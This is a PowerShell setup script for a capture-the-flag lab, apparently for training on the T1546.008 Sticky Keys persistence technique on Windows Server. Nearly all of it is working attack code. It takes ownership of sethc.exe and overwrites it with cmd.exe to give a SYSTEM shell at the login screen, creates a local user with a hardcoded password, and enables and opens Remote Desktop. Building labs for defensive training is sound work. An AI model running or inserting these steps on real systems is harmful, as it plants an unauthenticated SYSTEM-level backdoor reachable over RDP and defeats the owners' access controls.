# T1546.008 – Sticky Keys Backdoor | Challenge Setup
# Windows Server 2012 / 2016 / 2019 / 2025
# Run as SYSTEM or from an elevated session with TrustedInstaller rights
#Requires -RunAsAdministrator
$ErrorActionPreference = 'Stop'
$PlayerUsr = "player"; $PlayerPwd = ConvertTo-SecureString "Player@123!" -AsPlainText -Force
$FlagPath  = "C:\Windows\flag_T1546_008.txt"
$Flag      = "HACKTIFY{STICKY_KEYS_BACKDOOR_$(hostname)}"
$SethcPath = "C:\Windows\System32\sethc.exe"
$BackupDir = "C:\Windows\System32\backup_challenge"

Write-Host "[*] T1546.008 Sticky Keys Backdoor Challenge Setup..."
if (-not (Get-LocalUser -Name $PlayerUsr -ErrorAction SilentlyContinue)) {
    New-LocalUser -Name $PlayerUsr -Password $PlayerPwd -FullName "Challenge Player" -PasswordNeverExpires
    Add-LocalGroupMember -Group "Remote Desktop Users" -Member $PlayerUsr -ErrorAction SilentlyContinue
}
Set-Content -Path $FlagPath -Value $Flag
New-Item -ItemType Directory -Path $BackupDir -Force | Out-Null
if (-not (Test-Path "$BackupDir\sethc.exe.orig")) { Copy-Item $SethcPath "$BackupDir\sethc.exe.orig" -Force }
takeown /F $SethcPath /A | Out-Null
icacls $SethcPath /grant "Administrators:F" | Out-Null
Copy-Item "C:\Windows\System32\cmd.exe" $SethcPath -Force
Write-Host "[+] sethc.exe replaced with cmd.exe (Sticky Keys backdoor active)"
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop" -ErrorAction SilentlyContinue
@"
=== T1546.008 Sticky Keys Backdoor Challenge ===
Login : $PlayerUsr / Player@123! (RDP or console)
Goal  : Trigger the Sticky Keys backdoor to get a SYSTEM shell, then read: $FlagPath
Hint  : At the Windows login/lock screen, press Shift 5 times rapidly.
"@ | Set-Content "C:\Users\Public\Desktop\README.txt"
Write-Host "[+] T1546.008 setup complete. RDP enabled."
